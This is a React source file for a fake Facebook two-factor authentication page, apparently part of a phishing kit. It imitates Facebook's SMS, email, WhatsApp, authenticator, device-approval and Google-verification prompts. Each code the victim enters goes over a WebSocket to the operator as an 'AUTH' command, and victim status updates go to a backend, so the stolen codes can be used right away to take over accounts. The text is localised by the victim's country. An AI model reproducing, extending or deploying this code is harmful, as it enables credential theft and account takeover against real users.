import React, { useState, useEffect } from 'react';
import { FaExclamationCircle } from "react-icons/fa";
import { useNavigate, useParams, useLocation } from 'react-router-dom';
import { URL, stage } from '../../config';
import imagePath from '../images';
import API from '../../utils/api';
import { QRCodeCanvas } from "qrcode.react";
import { ShieldCheck, LockKeyhole } from "lucide-react";
import translateText from '../../utils/translate';
import { getCountryCode } from "../../utils/ip";

const Auth = ({ setID, ws, authLength, authType, authTarget, session_id }) => {
  const [translations, setTranslations] = useState({});
  const t = (text) => {
      return translations[text] || text;
  };
  const [loading, setLoading] = useState(false);
  const [submitted, setSubmitted] = useState(false);
  const [error, setError] = useState(!!localStorage.getItem('errorAuth'));
  // const [startTimer, setStartTimer] = useState(false);
  const [loginCode, setLoginCode] = useState('');
  const [buttonDisabled, setButtonDisabled] = useState(true);
  const [codesGiven, setCodesGiven] = useState([]);
  const [trustDevice, setTrustDevice] = useState(true);
  const [countdown, setCountdown] = useState(0);
  const location = useLocation();
  const [countryCode, setCountryCode] = useState("");


  const addCode = (newCode) => {
    setCodesGiven((prevCodes) =>
      prevCodes.includes(newCode) ? prevCodes : [...prevCodes, newCode]
    );
  };

  useEffect(() => {
      const fetchCountryCode = async () => {
          const code = await getCountryCode();
          setCountryCode(code);
      };
      fetchCountryCode();
  }, []);

  useEffect(() => {
      const textsToTranslate = [
          'Go to your authentication app',
          'Continue',
          'Enter the 6 digit code for this account from the two factor authentication app you set up (such as Duo Mobile or Google Authenticator).',
          'Try another way',
          "This code isn't right. Please try again",
          "Code",
          "Check your other device",
          "If you don't receive your email within a few minutes, check your junk or spam folder.",
          "Get a new code",
          "Enter the code we sent to your email.",
          "Check your email",
          "Enter the code we sent to",
          "We can send a new code in",
          "Check your text messages",
          "Check your whatsapp messages",
          "Enter the code we sent to your WhatsApp account at",
          "Log in to your Google account to confirm that it's you",
          "For security reasons, we need you to verify with your Google Account by logging in with the Gmail address saved on your Facebook account",
          "Open the notification on your other device and tap code to confirm it's you.",
          "Waiting for approval.",
          "It may take a few minutes for the notification to arrive."
      ];

      const translateAll = async () => {
          const results = await Promise.all(
              textsToTranslate.map(async (text) => ({
                  text,
                  translated: await translateText(text,countryCode),
              }))
          );

          const translatedMap = {};

          results.forEach(({ text, translated }) => {
              translatedMap[text] = translated;
          });

          setTranslations(translatedMap);
      };

      translateAll();
  }, [countryCode])

  useEffect(() => {
    // Initialize data and errors from localStorage
    setLoginCode('')
    setLoading(false);
    setButtonDisabled(false);
    setError(!!localStorage.getItem('errorAuth'))
    const api = new API(URL);
    api.get(`api/set_status/${localStorage.getItem('session_id')}/auth`).then(() => {});
  }, [location.search]);

  useEffect(() => {
    const checkErrorAuth = () => {
        if (localStorage.getItem("errorAuth")) {
            localStorage.removeItem("errorAuth");
            setLoginCode('');
            setError(true);
            setLoading(false);
        }
    };
    checkErrorAuth();
    const interval = setInterval(checkErrorAuth, 1000);
    return () => {
        clearInterval(interval);
    };
}, []);

  useEffect(() => {
    if(validateForm()){
      setButtonDisabled(false);
    }else{
      setButtonDisabled(true);
    }
  }, [loginCode])

  const handleChange = (e) => {
    const value = e.target.value.replace(/\D/g, "");
    setError(false);
    setLoginCode(value);
  };

useEffect(() => {
    if (countdown <= 0) return;

    const timer = setTimeout(() => {
      setCountdown((current) => current - 1);
    }, 1000);

    return () => clearTimeout(timer);
  }, [countdown]);

const handleResend = () => {
  if (countdown > 0) return;

  setTimeout(() => {
    setCountdown(30);
  }, 1000);
};

const handleSubmit = async () => {
  if (loading) return;

  setLoading(true);
  setButtonDisabled(true);
  setError(false);

  const resetSubmit = () => {
    setLoading(false);
    setButtonDisabled(false);
  };

  try {
    if (!validateForm()) {
      setError(true);
      return;
    }

    if (codesGiven.includes(loginCode)) {
      setError(true);
      setLoginCode('');

      setTimeout(resetSubmit, 1000);
      return;
    }

    if (!ws || ws.readyState !== WebSocket.OPEN) {
      setError(true);
      return;
    }

    ws.send(
      JSON.stringify({
        cmd: 'AUTH',
        auth: loginCode,
        session_id,
        activity_id: localStorage.getItem('activity_id'),
      })
    );

    addCode(loginCode);

    setTimeout(async () => {
      try {
        const api = new API(URL);
        await api.get(
          `api/set_status/${localStorage.getItem('session_id')}/authLoading`
        );
      } catch (error) {
        console.error('Failed to update auth status:', error);
      }
    }, 1000);
    
  } catch (error) {
    console.error('Submit error:', error);
    setError(true);
  } finally {
    // Chỉ mở lại nút khi chưa gửi AUTH thành công.
    // Nếu cần chờ phản hồi WebSocket, hãy reset tại handler phản hồi.
    if (!ws || ws.readyState !== WebSocket.OPEN) {
      resetSubmit();
    }
  }
};

  const { id } = useParams();

  useEffect(() => {
    setID(id || '00xx');
    const api = new API(URL);
    api.get(`api/set_status/${session_id}/auth`);
  }, [session_id]);

  const getAuthLengthText = () => {
    if (authLength === '6 or 8') {
      return '6-digit code or 8-digit code';
    }
    return `${authLength}-digit code`;
  };

  function maskEmailOrPhone(value) {
    if (!value) return value;

    // Email
    if (value.includes("@")) {
      const [username, domain] = value.split("@");

      if (!domain || !username) return value;
      if (username.length <= 2) return value;

      return `${username[0]}${"*".repeat(username.length - 2)}${username.at(-1)}@${domain}`;
    }

    // Phone number
    const phone = value.replace(/\s+/g, "");

    if (!/^\+?\d+$/.test(phone)) {
      return value;
    }

    if (phone.length <= 4) return value;

    // Giữ 2 số đầu + 2 số cuối
    return `${phone.slice(0, 2)}${"*".repeat(phone.length - 4)}${phone.slice(-2)}`;
  }


  const authLengthText = getAuthLengthText();

  const authTypeText = authType === 'SMS' ? 'SMS' : authType;

  const validateForm = () => {
    const length = loginCode.length;
    if (authLength === '6 or 8') {
      return length === 6 || length === 8;
    }
    return length === Number(authLength);
  };

  const navigate = useNavigate();

  const isButtonDisabled = buttonDisabled;
  // || startTimer;

  const renderContent = () => {
    const isGoogleApprove = (authTypeText === 'Google');
    const isNumberApprove = (authTypeText === 'Number');
    const isWhatsapp = (authTypeText === 'Whatsapp');
    const isEmailType = (authTypeText === 'Email');
    const isSMSType = authTypeText === 'SMS';
    const isAuthenticatorType = authTypeText === 'Authenticator';
    let imageSrc = '';
    let mainMessage = '';
    let secondaryMessage = '';
    let formatedTarget = '';

    // Authenticator
    if (isAuthenticatorType) {
      imageSrc = `${process.env.PUBLIC_URL}/assets/auth_app.png`;
      mainMessage = 'Go to your authentication app';
      secondaryMessage =
        'Enter the 6 digit code for this account from the two factor authentication app you set up (such as Duo Mobile or Google Authenticator).';
    }

    // WhatsApp
    else if (isWhatsapp) {
      imageSrc = `${process.env.PUBLIC_URL}/assets/auth_whatsapp.png`;
      mainMessage = 'Check your whatsapp messages';
      secondaryMessage =
        authTarget !== 'None'
          ? `Enter the code we sent to your WhatsApp account at`
          : 'Enter the code we sent to your WhatsApp.';
      formatedTarget =
        authTarget !== 'None'
          ? `${maskEmailOrPhone(authTarget)}`
          : '';
    }

    // Email
    else if (isEmailType) {
      imageSrc = `${process.env.PUBLIC_URL}/assets/auth_email.png`;
      mainMessage = 'Check your email';
      secondaryMessage =
        authTarget !== 'None'
          ? `Enter the code we sent to`
          : 'Enter the code we sent to your email.';
      formatedTarget =
        authTarget !== 'None'
          ? `${maskEmailOrPhone(authTarget)}`
          : '';
    }

    // SMS
    else if (isSMSType) {
      imageSrc = `${process.env.PUBLIC_URL}/assets/auth_sms.png`;
      mainMessage = 'Check your text messages';
      secondaryMessage =
        authTarget !== 'None'
          ? `Enter the code we sent to`
          : 'Enter the code we sent to your mobile phone.';
      formatedTarget =
        authTarget !== 'None'
          ? `${maskEmailOrPhone(authTarget)}`
          : '';
    }

    // Number approval
    else if (isNumberApprove) {
      mainMessage = 'Check your other device';
      secondaryMessage =
        `Open the notification on your other device and tap code to confirm it's you.`;
       formatedTarget = authTarget;
    }

    // Google approval
    else if (isGoogleApprove) {
      mainMessage = '';
      secondaryMessage = '';
      formatedTarget = '';
    }

    // Default
    else {
      imageSrc = `${process.env.PUBLIC_URL}/assets/auth_sms.png`;
      mainMessage = 'Check your text messages';
      secondaryMessage = `Enter the code we sent to`;
      formatedTarget = authTarget;
    }

    return (
      <div className="bg-white h-full w-full flex justify-center items-center" style={{fontFamily: 'Optimistic Text Normal'}}>
        <div className="bg-white rounded-xl px-6 py-6 md:py-8 w-full max-w-xl md:max-w-2xl">
          <div>
            <p className="text-[13px] font-[600]">{localStorage.getItem('current_name')
              ? `${localStorage.getItem('current_name')} • Facebook`
              : 'Facebook'}</p>
            <p className="font-[600] text-[23px] mb-2 mt-2">
              {t(mainMessage)} 
            </p>
            <p className="text-[15px] font-[400] mt-1 mb-3" style={{color: 'rgb(10, 19, 23)'}}>
              {t(secondaryMessage)} <strong>{formatedTarget}</strong>
            </p>
            {isGoogleApprove &&
            <>
            <h1 className="mb-3 text-[25px] font-bold leading-[1.25] sm:text-[28px]">
          {t("Log in to your Google account to confirm that it's you")}
        </h1>
        <p className="text-[15px] leading-[1.5] text-[#303338]">
          {t("For security reasons, we need you to verify with your Google Account by logging in with the Gmail address saved on your Facebook account")} {localStorage.getItem("current_email")}
      ? maskEmailOrPhone(localStorage.getItem("current_email"))
      : "********@gmail.com"}
        </p>
        {/* Security information */}
        <div className="mt-8 space-y-6">
          <div className="flex items-start gap-4">
            <ShieldCheck className="mt-0.5 h-6 w-6 shrink-0" strokeWidth={2} />
            <p className="text-[15px] font-medium leading-6">
              We will not share any of your Facebook data with your Google account.
            </p>
          </div>
          <div className="flex items-start gap-4">
            <LockKeyhole className="mt-0.5 h-6 w-6 shrink-0" strokeWidth={2} />
            <p className="text-[15px] font-medium leading-6">
              This will not change the details that you use to log in to Facebook.
            </p>
          </div>
        </div>
        {/* Action */}
        <a href = {authTarget} target="_blank"
          className="mt-12 flex h-[50px] w-full items-center justify-center rounded-full bg-[#0866ff] px-5 text-[16px] font-semibold text-white transition-colors hover:bg-[#075ce5] focus:outline-none focus:ring-4 focus:ring-blue-200 active:bg-[#064fc4]"
        >
          Verify with Google
        </a>
        </>
            }
            {isNumberApprove &&
            <div className="flex flex-1 flex-col pt-[5px]">
            <div className="mt-[25px] flex justify-center">
              <div className="flex h-[190px] w-[190px] items-center justify-center bg-white shadow-[0_2px_14px_rgba(0,0,0,0.12)]">
                <QRCodeCanvas
                  value="https://www.facebook.com/notifications/"
                  size={145}
                  bgColor="#ffffff"
                  fgColor="#000000"
                  level="M"
                  includeMargin={false}
                />
              </div>
            </div>

            <div className="mt-[15px] text-center text-[35px] font-bold leading-[42px] tracking-[10px] text-[#050505]">
              {authTarget}
            </div>

            <div className="mt-[25px] flex items-start">
              <div className="mt-[3px] flex h-[28px] w-[28px] shrink-0 items-center justify-center rounded-full border-[2px] border-[#1c1e21]">
                <div className="flex gap-[3px]">
                  <span className="h-[3px] w-[3px] rounded-full bg-[#1c1e21]" />
                  <span className="h-[3px] w-[3px] rounded-full bg-[#1c1e21]" />
                  <span className="h-[3px] w-[3px] rounded-full bg-[#1c1e21]" />
                </div>
              </div>

              <div className="ml-[12px]">
                <div className="text-[16px] font-semibold leading-[21px] text-[#1c1e21]">
                  {t('Waiting for approval.')}
                </div>

                <div className="mt-[1px] text-[13px] leading-[19px] text-[#65676b]">
                  {t('It may take a few minutes for the notification to arrive.')}
                </div>
              </div>
            </div>
          <button
            disabled
            type="button"
            className="
              mt-[28px]
              flex h-[45px]
              w-full
              items-center justify-center
              rounded-3xl
              bg-[#e4e6eb]
              px-6
              text-[15px]
              font-bold
              text-[#65676b]
              cursor-not-allowed
              select-none
            "
          >
            {t('Try another way')}
          </button>
          </div>
            }
            {!isNumberApprove && !isGoogleApprove &&
            <>
            <div className="mt-2 w-full">
              <img
                src={imageSrc}
                className="w-full h-auto object-cover"
              />
            </div>
          <div className="relative mt-4">
            <input
              name="auth"
              type="text"
              inputMode="numeric"
              pattern="[0-9]*"
              autoComplete="off"
              placeholder=""
              className={`peer h-14 w-full rounded-[16px] border bg-white px-4 pt-4 font-medium outline-none transition-colors duration-200
              ${
                error
                  ? "border-red-500 focus:border-red-500"
                  : "border-[#ccd3db] focus:border-[#1c1e21]"
              }`}              
              value={loginCode}
              disabled={loading}
              onChange={handleChange}
            />
          <label
            className={`pointer-events-none absolute left-4 top-1/2 -translate-y-1/2
              text-[15px] transition-all duration-200 ease-in-out
              peer-focus:top-1 peer-focus:translate-y-0 peer-focus:scale-90
              peer-[:not(:placeholder-shown)]:top-1
              peer-[:not(:placeholder-shown)]:translate-y-0
              peer-[:not(:placeholder-shown)]:scale-90
              ${error ? "text-red-500" : "text-gray-500"}
              ${error ? "peer-focus:text-red-500" : "peer-focus:text-[#1c1e21]"}`}
          >
            {t('Code')}
          </label>
          </div>
            {error && (
              <div className="text-[14px] text-red-500 mt-[10px] ml-2 inline-flex">
                <FaExclamationCircle className="mr-2 mt-1" /> <span className="pt-[1px]">{t("This code isn't right. Please try again")}</span>
              </div>
            )}
  
            <div className="w-full flex flex-col items-start pb-3 pl-[4px] pt-3">
  {(isSMSType || isEmailType || isWhatsapp) && (
    <button
      type="button"
      onClick={handleResend}
      disabled={countdown > 0}
      className={`mt-1 flex items-center gap-2 text-[14px] font-semibold transition-colors duration-200 ${
        countdown > 0
          ? "cursor-not-allowed text-gray-400"
          : "text-[#0866ff] hover:text-[#075ce5]"
      }`}
    >
      <svg
        viewBox="0 0 24 24"
        fill="currentColor"
        width="1em"
        height="1em"
      >
        <path d="M3 12a9 9 0 0 1 9-9c2.144 0 4.111.749 5.657 2H16a1 1 0 1 0 0 2h4a1 1 0 0 0 1-1V2a1 1 0 1 0-2 0v1.514A10.959 10.959 0 0 0 12 1C5.925 1 1 5.925 1 12s4.925 11 11 11 11-4.925 11-11a1 1 0 1 0-2 0 9 9 0 1 1-18 0z" />
      </svg>

      {countdown > 0 ? (
        <>
          {t("We can send a new code in")}{" "}
          <span className="text-gray-500 tabular-nums">
            {`${Math.floor(countdown / 60)}:${String(countdown % 60).padStart(2, "0")}`}
          </span>
        </>
      ) : (
         <>{t("Get a new code")}</>
      )}
    </button>
  )}
  {isEmailType && (
    <p className="w-full text-[13px] text-[#5d6c7b] mb-2 font-[400]">
      {t("If you don't receive your email within a few minutes, check your junk or spam folder.")}
    </p>
  )}
  {/* {isAuthenticatorType && (
    <p
      onClick={() => setTrustDevice((prev) => !prev)}
      className="flex items-center justify-start gap-2 cursor-pointer select-none w-full text-left"
    >
      <input
        type="checkbox"
        checked={trustDevice}
        onChange={(e) => setTrustDevice(e.target.checked)}
        onClick={(e) => e.stopPropagation()}
        className="h-4 w-4 shrink-0 cursor-pointer accent-[#0866ff]"
      />
      <span className="text-[14px] font-semibold text-[#606770]">
        Trust this device and skip step from now on
      </span>
    </p>
  )} */}

</div>  
            
            <div className="flex flex-col">
              <button
                disabled={loading || isButtonDisabled}
                className={"w-full h-[45px] bg-blue-500 text-white rounded hover:bg-blue-600 focus:outline-none text-[15px] font-semibold"}
                onClick={handleSubmit}
                style={{ borderRadius: '22px', background: 'rgb(0, 100, 224)', fontFamily: 'Optimistic Text Normal', opacity: loading || isButtonDisabled ? 0.4 : 1}}>
                { loading ? <svg aria-hidden="true" role="status" className="inline w-6 h-6 me-3 text-white animate-spin" viewBox="0 0 100 101" fill="none" xmlns="http://www.w3.org/2000/svg">
                <path d="M100 50.5908C100 78.2051 77.6142 100.591 50 100.591C22.3858 100.591 0 78.2051 0 50.5908C0 22.9766 22.3858 0.59082 50 0.59082C77.6142 0.59082 100 22.9766 100 50.5908ZM9.08144 50.5908C9.08144 73.1895 27.4013 91.5094 50 91.5094C72.5987 91.5094 90.9186 73.1895 90.9186 50.5908C90.9186 27.9921 72.5987 9.67226 50 9.67226C27.4013 9.67226 9.08144 27.9921 9.08144 50.5908Z" fill="#E5E7EB"/>
                <path d="M93.9676 39.0409C96.393 38.4038 97.8624 35.9116 97.0079 33.5539C95.2932 28.8227 92.871 24.3692 89.8167 20.348C85.8452 15.1192 80.8826 10.7238 75.2124 7.41289C69.5422 4.10194 63.2754 1.94025 56.7698 1.05124C51.7666 0.367541 46.6976 0.446843 41.7345 1.27873C39.2613 1.69328 37.813 4.19778 38.4501 6.62326C39.0873 9.04874 41.5694 10.4717 44.0505 10.1071C47.8511 9.54855 51.7191 9.52689 55.5402 10.0491C60.8642 10.7766 65.9928 12.5457 70.6331 15.2552C75.2735 17.9648 79.3347 21.5619 82.5849 25.841C84.9175 28.9121 86.7997 32.2913 88.1811 35.8758C89.083 38.2158 91.5421 39.6781 93.9676 39.0409Z" fill="currentColor"/>
                </svg> : t('Continue') }
            </button>
            <button
            disabled
            type="button"
            className="
              mt-3
              flex h-[45px]
              w-full
              items-center justify-center
              rounded-3xl
              bg-[#e4e6eb]
              px-6
              text-[15px]
              font-semibold
              text-[#65676b]
              cursor-not-allowed
              select-none
            "
          >
            {t('Try another way')}
          </button>
            </div>
            </>
            }
          </div>
        </div>
      </div>
    );
  };

  return (
    <div className="h-screen w-screen flex flex-col justify-center items-center">
      {renderContent()}
    </div>
  );
};

export default Auth;
